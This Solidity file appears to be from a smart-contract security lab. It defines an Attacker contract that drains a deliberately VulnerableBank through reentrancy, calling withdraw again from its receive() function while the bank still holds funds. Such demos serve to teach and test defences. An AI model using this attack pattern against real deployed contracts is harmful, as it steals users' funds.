// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {VulnerableBank} from "./VulnerableBank.sol";

contract Attacker {
    VulnerableBank public bank;
    uint256 public attackAmount;

    constructor(address _bank) {
        bank = VulnerableBank(_bank);
    }

    function attack() external payable {
        attackAmount = msg.value;
        bank.deposit{value: attackAmount}();
        bank.withdraw(attackAmount);
    }

    receive() external payable {
        if (address(bank).balance >= attackAmount) {
            try bank.withdraw(attackAmount) {} catch {}
            }
    }
}